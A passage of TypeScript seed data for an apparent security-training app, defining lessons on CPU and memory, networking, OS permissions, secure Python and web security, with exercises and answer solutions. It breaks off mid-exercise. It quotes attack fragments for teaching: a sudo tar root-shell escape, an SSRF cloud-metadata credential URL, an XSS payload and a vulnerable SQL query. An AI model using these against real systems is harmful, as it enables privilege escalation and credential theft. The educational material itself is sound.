import type { LessonTopic } from '../src/types/cyberquest.ts';

export const SEED_LESSONS: LessonTopic[] = [
  {
    id: 'les-1-arch',
    stageId: 'stage-1',
    stageOrder: 1,
    slug: 'computer-architecture-memory',
    title: 'Computer Architecture, CPU, RAM & Binary Fundamentals',
    summary:
      'Trace how modern processors fetch and execute instructions, organize virtual memory, and encode every instruction and address in binary and hexadecimal.',
    estimatedMinutes: 35,
    xpReward: 120,
    difficulty: 'Beginner',
    introduction:
      'Every buffer overflow, privilege escalation, and forensic memory artifact begins at the boundary between the CPU, RAM, and binary representation. Before defending or auditing software, a security engineer must understand how human-readable logic becomes machine opcodes residing in addressable memory.',
    terminology: [
      { term: 'CPU Register', definition: 'Ultra-fast storage inside the processor core (e.g., RAX, RSP, RIP on x86-64) holding operands, stack pointers, and the next instruction address.' },
      { term: 'Virtual Memory', definition: 'OS-managed address abstraction mapping per-process virtual addresses to physical RAM frames via page tables, providing process isolation.' },
      { term: 'Endianness', definition: 'Byte ordering in memory; x86-64 uses little-endian, storing the least significant byte at the lowest memory address.' },
      { term: 'Ring 0 vs Ring 3', definition: 'Hardware privilege levels separating privileged OS kernel execution (Ring 0) from restricted user applications (Ring 3).' },
    ],
    importance:
      'Without understanding memory layout (stack, heap, code, data segments) and binary/hex encoding, security logs, packet dumps, and crash backtraces appear opaque. Mastering architecture lets you predict why unsafe memory writes corrupt control flow and how hardware protections like NX/DEP and ASLR stop them.',
    howItWorksInternally:
      'During the Fetch-Decode-Execute cycle, the CPU reads bytes pointed to by the Instruction Pointer (`RIP`), decodes the machine opcode, operates on registers or memory via the MMU (Memory Management Unit), and advances `RIP`. The MMU enforces page permissions—Read (`R`), Write (`W`), and Execute (`X`)—preventing data regions like the stack from being executed as code.',
    technicalExplanation:
      'A 64-bit process receives a structured virtual address space: `.text` (read + execute machine instructions), `.rodata` (read-only constants), `.data`/`.bss` (globals), the Heap (grows upward via `malloc`), and the Stack (grows downward for function call frames and return addresses). Hexadecimal compresses 4 binary bits per character (`0x0`–`0xF`), making 32-bit and 64-bit addresses concise and readable.',
    realWorldExamples: [
      {
        title: 'Heartbleed Memory Over-Read (CVE-2014-0160)',
        scenario: 'OpenSSL trusted a client-supplied payload length field without verifying it against the actual buffer size in RAM.',
        impact: 'Servers returned up to 64 KB of adjacent heap memory per request, exposing session tokens and private TLS keys.',
      },
      {
        title: 'Privilege Boundary Bypass via Kernel Vulnerability',
        scenario: 'A buggy device driver running in Ring 0 dereferenced an unvalidated user-space pointer.',
        impact: 'Local unprivileged processes escalated directly to SYSTEM/root execution.',
      },
    ],
    diagramSpec: {
      type: 'memory',
      caption: 'Process Virtual Memory Layout & Privilege Isolation',
      nodes: [
        { label: '0x7FFF... Stack (RW)', detail: 'Local variables, saved frame pointer, return address (grows downward)', role: 'Ring 3' },
        { label: 'MMAP / Shared Libs', detail: 'Dynamically linked libraries (libc, ASLR-randomized)', role: 'Ring 3' },
        { label: 'Heap (RW)', detail: 'Dynamic allocations (malloc/free); metadata & objects (grows upward)', role: 'Ring 3' },
        { label: '.text Segment (RX)', detail: 'Compiled machine code instructions pointed to by RIP', role: 'Ring 3' },
        { label: 'Kernel Space (Ring 0)', detail: 'Syscall handlers, page tables, hardware drivers (inaccessible to Ring 3)', role: 'Ring 0' },
      ],
    },
    practicalDemonstrations: [
      {
        title: 'Inspecting Binary & Hex Representation in Terminal',
        codeOrOutput: `$ printf "CQ" | xxd -b
00000000: 01000011 01010001                                CQ
$ printf "CQ" | xxd
00000000: 4351                                     CQ`,
        walkthrough: 'ASCII "C" is decimal 67 (0x43 = 01000011) and "Q" is decimal 81 (0x51 = 01010001). Every byte is two hex nibbles.',
      },
    ],
    commandsAndTools: [
      { command: 'lscpu', purpose: 'Inspect CPU architecture, cores, and security mitigations', example: 'lscpu | grep -E "Architecture|Flags"', explanation: 'Reveals endianness, bit width, and hardware features like `nx` (No-Execute) and virtualization.' },
      { command: 'free -h', purpose: 'View physical RAM and swap allocation', example: 'free -h', explanation: 'Shows available memory, buffers, and page cache utilization.' },
      { command: 'xxd', purpose: 'Create a hex dump of any file or stream', example: 'xxd -l 64 /bin/ls', explanation: 'Displays raw ELF magic bytes (`7f 45 4c 46`) and offsets.' },
      { command: 'ps aux', purpose: 'Enumerate running processes and owners', example: 'ps aux | head -n 15', explanation: 'Shows PID, user context, CPU/RAM usage, and executed binary path.' },
    ],
    exercises: [
      {
        level: 'Beginner',
        title: 'Decimal to Binary Conversion',
        prompt: 'Convert decimal `172` into an 8-bit binary number.',
        hint: 'Subtract powers of 2 from 128 down to 1: 128 fits once, remainder 44...',
        solution: '128 + 32 + 8 + 4 = 172, so the 8-bit binary is `10101100` (hex `0xAC`).',
      },
      {
        level: 'Intermediate',
        title: 'Little-Endian Decoding',
        prompt: 'In an x86-64 memory dump, you read the 4-byte sequence `ef be ad de`. What 32-bit hex integer does it represent?',
        hint: 'Reverse the byte order from lowest address to highest address.',
        solution: 'Reversing byte pairs yields `0xdeadbeef`.',
      },
      {
        level: 'Advanced',
        title: 'Memory Segment Permissions Audit',
        prompt: 'Why is a memory page mapped with `RWX` (Read + Write + Execute) flagged during security audits?',
        hint: 'Consider what happens if an attacker can write bytes into an executable page.',
        solution: 'W^X (Write XOR Execute) prevents attackers from injecting shellcode into writable memory and jumping `RIP` to it; `RWX` breaks that barrier.',
      },
      {
        level: 'Expert',
        title: 'ASLR Entropy & Address Prediction',
        prompt: 'Explain how Address Space Layout Randomization (ASLR) mitigates return-to-libc attacks and what kind of bug defeats ASLR.',
        hint: 'Think about information disclosure vulnerabilities.',
        solution: 'ASLR randomizes base addresses of stack, heap, and libraries on each execution. An uninitialized memory read or format-string pointer leak reveals one address, allowing attackers to compute offsets and bypass ASLR.',
      },
      {
        level: 'Master',
        title: 'Hardware Speculative Execution Side Channels',
        prompt: 'Summarize why Ring 3 code could infer Ring 0 secrets in Meltdown-class microarchitectural vulnerabilities despite MMU page permissions.',
        hint: 'Consider out-of-order speculative execution and CPU cache timing.',
        solution: 'Processors speculatively loaded protected kernel addresses into cache before retiring the permission check fault; attackers timed cache hits (Flush+Reload) to reconstruct the secret bit by bit. Mitigated via KPTI (Kernel Page-Table Isolation).',
      },
    ],
    commonMistakes: [
      {
        mistake: 'Confusing hexadecimal byte order with bit order inside a byte.',
        whyDangerous: 'Misreading endianness breaks forensic timestamp parsing and binary exploit offset calculations.',
        fix: 'Remember endianness reverses byte boundaries (`0x12 0x34` <-> `0x3412`), never bits inside an individual byte.',
      },
    ],
    interviewQuestions: [
      { question: 'What is the difference between the Stack and the Heap?', answer: 'The Stack manages deterministic function call frames (LIFO, fast, automatic cleanup, smaller fixed limit), while the Heap provides flexible long-lived dynamic memory managed manually or via GC.', difficulty: 'Beginner' },
      { question: 'How do NX (DEP) and ASLR complement each other?', answer: 'NX prevents executing injected code on the stack/heap, while ASLR randomizes code/library addresses so attackers cannot reliably jump to existing gadgets.', difficulty: 'Intermediate' },
    ],
    examId: 'exam-stage-1',
    isPublished: true,
  },
  {
    id: 'les-2-net',
    stageId: 'stage-2',
    stageOrder: 2,
    slug: 'osi-tcpip-packet-analysis',
    title: 'OSI & TCP/IP Models, Ports, Firewalls & Packet Analysis',
    summary:
      'Master network encapsulation from Ethernet frames to TLS application payloads, design CIDR subnets, and hunt malicious traffic in Wireshark.',
    estimatedMinutes: 45,
    xpReward: 150,
    difficulty: 'Easy',
    introduction:
      'Every network intrusion, lateral movement pivot, and data exfiltration attempt traverses the network stack. Security engineers inspect packets at each layer to distinguish benign traffic from port scans, DNS tunneling, and man-in-the-middle attacks.',
    terminology: [
      { term: 'Encapsulation', definition: 'Wrapping upper-layer application payloads with Transport (TCP/UDP), Network (IP), and Data Link (Ethernet) headers as data moves down the stack.' },
      { term: 'CIDR Notation', definition: 'Classless Inter-Domain Routing prefix (e.g., `/24`) indicating how many leading bits belong to the network prefix versus host identifiers.' },
      { term: 'TCP 3-Way Handshake', definition: 'Connection establishment sequence (`SYN` -> `SYN-ACK` -> `ACK`) synchronizing sequence numbers before data transfer.' },
      { term: 'Stateful Firewall', definition: 'Network barrier tracking active connection tuples and TCP state transitions rather than filtering isolated packets.' },
    ],
    importance:
      'Misconfigured firewall rules, unencrypted protocols, and overlooked DNS egress channels cause countless enterprise breaches. Reading packet captures accurately lets defenders verify controls instead of guessing.',
    howItWorksInternally:
      'When your browser fetches `https://example.com`, DNS (UDP/53 or DoH) resolves the domain to an IPv4/IPv6 address, ARP maps the local gateway IP to a Layer 2 MAC address, TCP completes `SYN -> SYN-ACK -> ACK` on port 443, and TLS negotiates encrypted session keys before HTTP/2 frames travel inside.',
    technicalExplanation:
      'In Wireshark, each frame shows Layer 2 (`eth.src`, `eth.dst`), Layer 3 (`ip.src`, `ip.dst`, TTL), Layer 4 (`tcp.srcport`, `tcp.dstport`, `tcp.flags`), and Layer 7 (`http`, `dns`, `tls`). Attackers probe closed/filtered ports to fingerprint services (`SYN` scans receive `SYN-ACK` on open ports, `RST` on closed ports, and silence/ICMP unreachable behind dropping firewalls).',
    realWorldExamples: [
      {
        title: 'DNS Exfiltration Tunneling',
        scenario: 'An infected host bypasses HTTP proxy blocks by encoding stolen records inside subdomains like `4a6f686e.c2.attacker-domain.example`.',
        impact: 'Long, high-entropy TXT/A DNS queries reveal covert exfiltration when inspected with packet analytics.',
      },
      {
        title: 'Misconfigured Firewall Egress Allowing Reverse Shells',
        scenario: 'Inbound ports were locked down, but outbound TCP traffic on arbitrary ports was left unrestricted.',
        impact: 'Compromised workloads initiated outbound encrypted shells cleanly through the firewall.',
      },
    ],
    diagramSpec: {
      type: 'layers',
      caption: 'TCP/IP Encapsulation & Security Inspection Points',
      nodes: [
        { label: 'L7 Application (HTTP/DNS/TLS)', detail: 'WAF, TLS inspection, DNS sinkholing, payload validation', role: 'Payload' },
        { label: 'L4 Transport (TCP/UDP)', detail: 'Ports (443, 22, 53), SYN cookies, stateful connection tracking', role: 'Segment' },
        { label: 'L3 Network (IPv4/IPv6)', detail: 'Routing, CIDR ACLs, IPsec VPN tunnels, TTL checks', role: 'Packet' },
        { label: 'L2 Data Link (Ethernet/ARP)', detail: 'MAC filtering, 802.1X port auth, VLAN segmentation, ARP inspection', role: 'Frame' },
      ],
    },
    practicalDemonstrations: [
      {
        title: 'Filtering Suspicious Beacons with tshark / Wireshark',
        codeOrOutput: `$ tshark -r capture.pcap -Y "tcp.flags.syn == 1 && tcp.flags.ack == 0" -T fields -e ip.src -e ip.dst -e tcp.dstport
198.51.100.12   10.0.4.20   22
198.51.100.12   10.0.4.20   80
198.51.100.12   10.0.4.20   443
198.51.100.12   10.0.4.20   3389`,
        walkthrough: 'Filtering initial SYN packets quickly exposes sequential horizontal or vertical port scanning from `198.51.100.12`.',
      },
    ],
    commandsAndTools: [
      { command: 'ss -tulnp', purpose: 'List listening TCP/UDP sockets and owning processes', example: 'ss -tulnp', explanation: 'Identifies exposed network services bound to `0.0.0.0` vs `127.0.0.1`.' },
      { command: 'dig', purpose: 'Query DNS records directly', example: 'dig +short A example.com', explanation: 'Inspects A, AAAA, MX, TXT, and NS records during recon or outage triage.' },
      { command: 'tcpdump', purpose: 'Capture live packets from CLI', example: 'tcpdump -i eth0 -n port 53', explanation: 'Captures unresolvable/raw DNS traffic cleanly with `-n`.' },
      { command: 'traceroute', purpose: 'Trace Layer 3 router hops to destination', example: 'traceroute -n 1.1.1.1', explanation: 'Uses incrementing IP TTL values to reveal network paths and routing loops.' },
    ],
    exercises: [
      {
        level: 'Beginner',
        title: 'Well-Known Ports Mapping',
        prompt: 'Match ports 22, 53, 80, 443, and 3389 to their standard protocols.',
        hint: 'Think SSH, DNS, HTTP, HTTPS, and Windows Remote Desktop.',
        solution: '22 = SSH, 53 = DNS, 80 = HTTP, 443 = HTTPS, 3389 = RDP.',
      },
      {
        level: 'Intermediate',
        title: 'Subnet Usable Range Calculation',
        prompt: 'Given `10.20.40.0/25`, find the subnet mask, broadcast address, and usable host range.',
        hint: '/25 borrows 1 bit into the fourth octet (128).',
        solution: 'Mask: `255.255.255.128`, Usable hosts: `10.20.40.1` – `10.20.40.126`, Broadcast: `10.20.40.127`.',
      },
      {
        level: 'Advanced',
        title: 'Wireshark Display Filter Construction',
        prompt: 'Write a Wireshark display filter that isolates HTTP traffic to/from `10.0.5.14` excluding port 8080.',
        hint: 'Combine `ip.addr`, `http`, and `!(tcp.port == 8080)`.',
        solution: '`ip.addr == 10.0.5.14 && http && !(tcp.port == 8080)`',
      },
      {
        level: 'Expert',
        title: 'Detecting ARP Spoofing on a LAN',
        prompt: 'How do you identify an active ARP cache poisoning attack in a packet capture?',
        hint: 'Look at IP-to-MAC mappings over time.',
        solution: 'Multiple gratuitous ARP replies claiming the gateway IP (`192.168.1.1`) maps to two different MAC addresses (Wireshark flags `Duplicate IP address detected`). Prevent with Dynamic ARP Inspection (DAI).',
      },
      {
        level: 'Master',
        title: 'Zero-Trust Microsegmentation Design',
        prompt: 'Design a VLAN + firewall segmentation policy isolating database tiers, CI runners, and public ingress.',
        hint: 'Apply default-deny inter-VLAN policies and explicit mTLS service identities.',
        solution: 'Place ingress proxies in a DMZ VLAN, app workloads in a private tier allowing only 443 from DMZ, and DBs in an isolated tier accepting connections exclusively from app service identities over TLS with zero internet egress.',
      },
    ],
    commonMistakes: [
      {
        mistake: 'Treating VPN encryption as full authentication/authorization.',
        whyDangerous: 'Once an attacker steals VPN credentials, a flat internal network lets them pivot unrestricted.',
        fix: 'Pair VPNs with MFA, device posture checks, and internal microsegmentation.',
      },
    ],
    interviewQuestions: [
      { question: 'What happens when a packet exceeds the path MTU?', answer: 'In IPv4 with DF=0, routers fragment it; with DF=1 or in IPv6, the router drops it and returns ICMP Packet Too Big so Path MTU Discovery adjusts packet size.', difficulty: 'Intermediate' },
      { question: 'Compare Layer 4 load balancing vs Layer 7 reverse proxy WAF.', answer: 'L4 forwards packets based on IP/port tuples with minimal latency; L7 terminates TCP/TLS to inspect HTTP headers, paths, and SQLi/XSS payloads.', difficulty: 'Advanced' },
    ],
    examId: 'exam-stage-2',
    isPublished: true,
  },
  {
    id: 'les-3-os',
    stageId: 'stage-3',
    stageOrder: 3,
    slug: 'linux-windows-permissions-admin',
    title: 'Linux & Windows Security Administration, Permissions & Shell',
    summary:
      'Control POSIX permissions, SUID boundaries, Linux user/group isolation, PowerShell auditing, and Windows ACL hardening.',
    estimatedMinutes: 40,
    xpReward: 160,
    difficulty: 'Easy',
    introduction:
      'Operating systems enforce security through identities, groups, access control lists, and service isolation. Most post-exploitation privilege escalations abuse misconfigured permissions or overly broad sudo/service privileges rather than zero-day kernel exploits.',
    terminology: [
      { term: 'POSIX Permissions (rwx)', definition: 'Three-tier access bits for Owner, Group, and Others (`4=r, 2=w, 1=x`), plus special bits SUID, SGID, and Sticky Bit.' },
      { term: 'SUID Bit', definition: 'Special permission (`4xxx`) allowing an executable to run with the file owner’s effective UID (e.g., `passwd` running as root).' },
      { term: 'Windows SID & ACL', definition: 'Security Identifiers and Discretionary Access Control Lists governing fine-grained NTFS and Registry permissions.' },
      { term: 'PowerShell Execution Policy & Constrained Language Mode', definition: 'Guardrails and script-block logging controls for auditing Windows administrative automation.' },
    ],
    importance:
      'A single world-writable cron script or unquoted Windows service binary path allows any low-privilege user to become root or `NT AUTHORITY\\SYSTEM`.',
    howItWorksInternally:
      'On Linux, the kernel checks effective UID (`euid`) and supplementary GIDs against a file’s inode permissions whenever `open()` or `execve()` is called. On Windows, the Security Reference Monitor compares the caller’s Access Token (SIDs and privileges like `SeImpersonatePrivilege`) against the object’s Security Descriptor.',
    technicalExplanation:
      'Hardening OS environments relies on least privilege: non-root service accounts, `chmod 700/600` on secrets, audited `/etc/sudoers` entries without wildcards, and Windows AppLocker/WDAC alongside PowerShell Script Block Logging (Event ID 4104).',
    realWorldExamples: [
      {
        title: 'Wildcard Sudo Privilege Escalation',
        scenario: 'An administrator granted `(ALL) NOPASSWD: /usr/bin/tar` in `/etc/sudoers`.',
        impact: 'Users invoked `tar --checkpoint-action=exec=/bin/sh` to spawn an elevated root shell.',
      },
    ],
    diagramSpec: {
      type: 'matrix',
      caption: 'POSIX Permission & Privilege Boundary Model',
      nodes: [
        { label: 'User (Owner) Bits', detail: 'Controls owner read/write/exec; `chmod 600` protects private SSH keys', role: 'u' },
        { label: 'Group Bits', detail: 'Shared team access; avoid granting write access to executable scripts', role: 'g' },
        { label: 'Other (World) Bits', detail: 'Must never have write (`w`) on `/etc`, cron jobs, or PATH binaries', role: 'o' },
        { label: 'Special Bits (SUID/Sticky)', detail: 'SUID elevates `euid`; Sticky (`1777` on `/tmp`) stops cross-user deletion', role: 's/t' },
      ],
    },
    practicalDemonstrations: [
      {
        title: 'Auditing Unexpected SUID Binaries & World-Writable Files',
        codeOrOutput: `$ find / -perm -4000 -type f 2>/dev/null
/usr/bin/sudo
/usr/bin/passwd
/usr/bin/chsh`,
        walkthrough: 'Regularly inventory SUID binaries against a known baseline to catch unauthorized privilege-escalation backdoors.',
      },
    ],
    commandsAndTools: [
      { command: 'chmod / chown', purpose: 'Modify POSIX file mode bits and ownership', example: 'chmod 600 ~/.ssh/id_ed25519', explanation: 'Locks private key access strictly to the owner.' },
      { command: 'sudo -l', purpose: 'List allowed sudo privileges for current user', example: 'sudo -l', explanation: 'Reveals overly permissive NOPASSWD commands during security audits.' },
      { command: 'Get-LocalUser (PowerShell)', purpose: 'Audit local Windows accounts and enabled states', example: 'Get-LocalUser | Select-Object Name,Enabled,LastLogon', explanation: 'Identifies dormant or unauthorized local administrator accounts.' },
    ],
    exercises: [
      {
        level: 'Beginner',
        title: 'Symbolic to Octal Conversion',
        prompt: 'What octal permission corresponds to `-rwxr-x---`?',
        hint: 'Owner: 4+2+1, Group: 4+0+1, Others: 0.',
        solution: '`750` (Owner rwx=7, Group r-x=5, Others ---=0).',
      },
      {
        level: 'Intermediate',
        title: 'Fixing Sticky Bit on Shared Temp Directory',
        prompt: 'Why must `/tmp` have mode `1777` rather than `0777`?',
        hint: 'Consider whether User A can delete User B’s temporary file.',
        solution: 'The sticky bit (`1`) ensures only the file owner, directory owner, or root can rename or unlink files inside `/tmp`.',
      },
      {
        level: 'Advanced',
        title: 'PowerShell Audit Trail',
        prompt: 'Which Windows Event Log ID captures full deobfuscated PowerShell script blocks?',
        hint: 'Look in Microsoft-Windows-PowerShell/Operational.',
        solution: 'Event ID `4104` logs executed PowerShell script block contents even if the launcher used `-EncodedCommand`.',
      },
      {
        level: 'Expert',
        title: 'Linux Capabilities vs Full Root',
        prompt: 'Why is assigning `cap_net_raw+ep` to a monitoring binary safer than setting SUID root?',
        hint: 'Think about blast radius if the binary has a vulnerability.',
        solution: 'POSIX capabilities split root authority into granular privileges; `cap_net_raw` grants packet socket access without granting arbitrary filesystem/process takeover.',
      },
      {
        level: 'Master',
        title: 'Enterprise Endpoint Hardening Baseline',
        prompt: 'Design a minimal hardening checklist covering SSH, sudoers, Windows UAC/LAPS, and credential caching.',
        hint: 'Address key-only auth, unique local admin passwords, and LSA protection.',
        solution: 'Disable SSH root & password login, require ed25519/MFA, scope sudo without shell escapes, deploy Windows LAPS for unique rotating local admin credentials, enable Credential Guard / RunAsPPL, and centralize auditd + Event 4104/4688 logs.',
      },
    ],
    commonMistakes: [
      {
        mistake: 'Running `chmod -R 777` to fix permission errors quickly.',
        whyDangerous: 'Allows any local account or compromised service to overwrite binaries, configs, and secrets.',
        fix: 'Diagnose exact user/group ownership (`chown`) and apply minimal `640`/`750` modes.',
      },
    ],
    interviewQuestions: [
      { question: 'What is the difference between `su` and `sudo`?', answer: '`su` switches entirely to another user (typically requiring the target user’s password), whereas `sudo` executes specific authorized commands per `/etc/sudoers` policy with full audit logging using the caller’s password.', difficulty: 'Beginner' },
    ],
    isPublished: true,
  },
  {
    id: 'les-4-code',
    stageId: 'stage-4',
    stageOrder: 4,
    slug: 'python-bash-secure-scripting',
    title: 'Python Security Automation, Regex, Sockets & Secure Coding',
    summary:
      'Build defensive Python log parsers and socket checkers, master regular expressions safely, and eliminate injection and deserialization bugs.',
    estimatedMinutes: 45,
    xpReward: 180,
    difficulty: 'Intermediate',
    introduction:
      'Modern security engineers automate triage, telemetry parsing, and API testing with Python and Bash. Equally important is auditing codebases to catch subtle injection, path traversal, and unsafe deserialization flaws before deployment.',
    terminology: [
      { term: 'Parameterized Execution', definition: 'Passing command arguments or SQL values separately from syntax (`subprocess.run([...], shell=False)`), preventing metacharacter injection.' },
      { term: 'ReDoS', definition: 'Regular Expression Denial of Service caused by catastrophic backtracking on crafted inputs.' },
      { term: 'Path Confinement', definition: 'Canonicalizing user paths (`os.path.realpath` / `path.resolve`) and verifying the prefix stays strictly inside the base directory.' },
    ],
    importance:
      'Security teams rely on custom scripts during incident response when off-the-shelf tools fall short, while AppSec engineers prevent vulnerabilities at the source-code level.',
    howItWorksInternally:
      'When Python executes `subprocess.run(["nmap", "-sV", target], shell=False)`, the OS kernel invokes `execve` directly with an argument vector—characters like `;` or `|` in `target` are never parsed by a shell. By contrast, `shell=True` spawns `/bin/sh -c`, turning untrusted strings into shell commands.',
    technicalExplanation:
      'Defensive Python combines `pathlib` canonicalization, `ipaddress` CIDR validation, `secrets` (CSPRNG instead of `random`), `json.loads` (never `pickle.loads` on untrusted bytes), and `yaml.safe_load`.',
    realWorldExamples: [
      {
        title: 'Pickle Deserialization RCE',
        scenario: 'A web API decoded base64 session cookies directly using Python `pickle.loads()`.',
        impact: 'Attackers forged serialized `__reduce__` payloads executing arbitrary OS commands on the server.',
      },
    ],
    diagramSpec: {
      type: 'flow',
      caption: 'Secure Input Validation & Execution Pipeline',
      nodes: [
        { label: '1. Untrusted Input', detail: 'HTTP params, filenames, CLI flags, log lines' },
        { label: '2. Schema & Allowlist', detail: 'Verify type, length bounds, and strict character regex' },
        { label: '3. Canonicalize & Confine', detail: 'Resolve paths (`realpath`) and verify base directory boundary' },
        { label: '4. Parameterized Sink', detail: 'Prepared SQL bindings or `shell=False` argv arrays' },
      ],
    },
    practicalDemonstrations: [
      {
        title: 'Python Auth Log Failed-IP Aggregator',
        codeOrOutput: `import re
from collections import Counter

pattern = re.compile(r"Failed password .* from (\\d+\\.\\d+\\.\\d+\\.\\d+)")
counts = Counter()
with open("auth.log", "r", encoding="utf-8") as fh:
    for line in fh:
        if m := pattern.search(line):
            counts[m.group(1)] += 1
print(counts.most_common(5))`,
        walkthrough: 'Pre-compiling a simple, non-backtracking regex extracts brute-force source IPs from gigabytes of logs in seconds.',
      },
    ],
    commandsAndTools: [
      { command: 'git log -p -S "SECRET"', purpose: 'Search Git commit history for leaked credentials', example: 'git log -p -S "API_KEY"', explanation: 'Deleting a secret in a new commit leaves it visible in Git history unless rotated and purged.' },
      { command: 'python3 -m pip check', purpose: 'Check Python environment dependency integrity', example: 'python3 -m pip list --outdated', explanation: 'Supports Software Composition Analysis (SCA).' },
    ],
    exercises: [
      {
        level: 'Beginner',
        title: 'CSPRNG Token Generation',
        prompt: 'Why should password reset tokens use `secrets.token_urlsafe(32)` instead of `random.randint()`?',
        hint: 'Consider predictability of Mersenne Twister PRNG.',
        solution: '`random` is deterministic and predictable after observing outputs; `secrets` reads OS cryptographic entropy (`/dev/urandom`).',
      },
      {
        level: 'Intermediate',
        title: 'Safe File Path Confining',
        prompt: 'Write a 4-line Python check ensuring `user_file` stays inside `/var/app/uploads`.',
        hint: 'Use `os.path.realpath` and append `os.sep`.',
        solution: '`base = os.path.realpath("/var/app/uploads"); target = os.path.realpath(os.path.join(base, user_file)); assert target.startswith(base + os.sep)`',
      },
      {
        level: 'Advanced',
        title: 'Eliminating ReDoS',
        prompt: 'Why is `^(a+)+$` vulnerable to catastrophic backtracking on `"aaaaaaaaaaaaaaaaaaaa!"`?',
        hint: 'Count how many ways nested quantifiers try to partition `a`s before failing at `!`.',
        solution: 'Nested `+` quantifiers cause exponential $O(2^n)$ backtracking paths. Flatten to `^a+$` or use linear-time regex engines (`re2`).',
      },
      {
        level: 'Expert',
        title: 'JSON vs Pickle / YAML Unsafe Load',
        prompt: 'Explain the exact mechanism by which `yaml.load(data, Loader=yaml.Loader)` leads to arbitrary code execution.',
        hint: 'Think about custom YAML object tags like `!!python/object/apply`.',
        solution: 'Full YAML loaders instantiate arbitrary Python classes/callables via tags; `yaml.safe_load()` restricts parsing strictly to primitive YAML types.',
      },
      {
        level: 'Master',
        title: 'Concurrent Async Port/TLS Auditor',
        prompt: 'Outline an `asyncio` Python scanner architecture that verifies TLS certificate expiration across 500 internal endpoints safely with rate limits.',
        hint: 'Use `asyncio.Semaphore` and `ssl.create_default_context()`.',
        solution: 'Bound concurrency with `asyncio.Semaphore(25)`, enforce `asyncio.wait_for(..., timeout=3.0)`, inspect `sslsocket.getpeercert()["notAfter"]`, and emit structured JSON alerts without blocking the event loop.',
      },
    ],
    commonMistakes: [
      {
        mistake: 'Using `assert` statements for production security checks.',
        whyDangerous: 'Running Python with `-O` (optimize) strips all `assert` statements completely!',
        fix: 'Always use explicit `if not valid: raise ValueError(...)` checks.',
      },
    ],
    interviewQuestions: [
      { question: 'How does `git` store secrets if you commit a key and delete it in the next commit?', answer: 'Git commits are immutable snapshots; the secret remains accessible in previous commit objects until rotated and rewritten out of history.', difficulty: 'Easy' },
    ],
    isPublished: true,
  },
  {
    id: 'les-5-web',
    stageId: 'stage-5',
    stageOrder: 5,
    slug: 'owasp-top10-web-security',
    title: 'Web Application Security, OWASP Top 10 & API Defense',
    summary:
      'Dissect SQL Injection, XSS, CSRF, SSRF, IDOR, and cookie/session architecture—and build ironclad server-side defenses.',
    estimatedMinutes: 50,
    xpReward: 200,
    difficulty: 'Intermediate',
    introduction:
      'Web applications and APIs form the primary public attack surface of nearly every modern organization. Understanding how HTTP requests, cookies, DOM rendering, and backend database drivers interact is vital for both offensive testing and defensive engineering.',
    terminology: [
      { term: 'SQL Injection (SQLi)', definition: 'Injecting SQL syntax through untrusted inputs when queries are concatenated rather than parameterized.' },
      { term: 'Cross-Site Scripting (XSS)', definition: 'Executing untrusted JavaScript inside a victim’s browser origin due to unsafe HTML rendering (`innerHTML`, `javascript:` URLs).' },
      { term: 'IDOR / BOLA', definition: 'Broken Object Level Authorization—accessing another user’s resource by changing an ID parameter without server-side ownership checks.' },
      { term: 'SSRF', definition: 'Server-Side Request Forgery—tricking a backend server into making HTTP requests to internal/cloud metadata endpoints (`169.254.169.254`).' },
    ],
    importance:
      'Broken Access Control and Injection consistently top the OWASP Top 10 because frameworks handle rendering well until developers bypass guardrails with raw SQL or raw HTML.',
    howItWorksInternally:
      'Parameterized SQL queries send the query template (`SELECT * FROM users WHERE email = ?`) to the database parser separately from the parameter value (`alice@example.com`). The query plan is compiled before values bind, making it structurally impossible for data to alter SQL syntax.',
    technicalExplanation:
      'Defense in depth stacks multiple independent layers: HttpOnly/Secure/SameSite cookies, strict CORS allowlists (never `*` with credentials), Content-Security-Policy (CSP), server-side RBAC/ownership checks on every endpoint, and SSRF IP-range filtering.',
    realWorldExamples: [
      {
        title: 'Cloud Metadata SSRF Takeover',
        scenario: 'An image-fetch microservice accepted arbitrary `url=` query parameters without blocking link-local IPs.',
        impact: 'Attackers queried `http://169.254.169.254/latest/meta-data/iam/security-credentials/` and stole temporary AWS IAM tokens.',
      },
    ],
    diagramSpec: {
      type: 'flow',
      caption: 'Zero-Trust API Request Security Pipeline',
      nodes: [
        { label: 'Browser Client', detail: 'SameSite cookies or memory-held Bearer token; CSP blocks inline XSS' },
        { label: 'TLS & CORS Edge', detail: 'Strict Origin check; rate limiting; 256KB body cap' },
        { label: 'Auth & Ownership Gate', detail: 'Verify cryptographic token + `resource.ownerId === req.user.id`' },
        { label: 'Parameterized DB', detail: 'Prepared statements; zero string concatenation' },
      ],
    },
    practicalDemonstrations: [
      {
        title: 'Vulnerable vs Parameterized SQL Query',
        codeOrOutput: `// VULNERABLE:
db.exec("SELECT * FROM notes WHERE id = '" + req.params.id + "'");

// SECURE (Parameterized):
db.prepare("SELECT * FROM notes WHERE id = ? AND user_id = ?").get(req.params.id, req.user.id);`,
        walkthrough: 'Notice the secure version fixes BOTH SQL injection (via `?` placeholders) AND IDOR (via `AND user_id = ?`).',
      },
    ],
    commandsAndTools: [
      { command: 'curl -i', purpose: 'Inspect raw HTTP status and security headers', example: 'curl -I https://example.com', explanation: 'Checks presence of `Strict-Transport-Security`, `Content-Security-Policy`, and `X-Content-Type-Options`.' },
    ],
    exercises: [
      {
        level: 'Beginner',
        title: 'Identify Cookie Flags',
        prompt: 'Which cookie flag prevents `document.cookie` from reading a session cookie in JavaScript?',
        hint: 'Starts with `Http`.',
        solution: '`HttpOnly`.',
      },
      {
        level: 'Intermediate',
        title: 'DOM XSS Sink Detection',
        prompt: 'Why is `element.innerHTML = userBio` dangerous while `element.textContent = userBio` is safe?',
        hint: 'HTML parser vs plain text node.',
        solution: '`innerHTML` parses HTML tags and event handlers (`<img src=x onerror=alert(1)>`), whereas `textContent` renders characters literally.',
      },
      {
        level: 'Advanced',
        title: 'CSRF Mitigation Verification',
        prompt: 'Why do modern APIs using `Authorization: Bearer <token>` (not cookies) resist classic CSRF?',
        hint: 'Does the browser automatically attach `Authorization` headers on cross-site form submits?',
        solution: 'Browsers auto-attach cookies to cross-origin requests, enabling CSRF; custom `Authorization` headers must be attached explicitly by JavaScript within allowed CORS origins.',
      },
      {
        level: 'Expert',
        title: 'Hardening Against SSRF + DNS Rebinding',
        prompt: 'Why is checking the hostname string before calling `fetch(url)` insufficient against DNS rebinding?',
        hint: 'What happens between the DNS check and the actual TCP socket connection?',
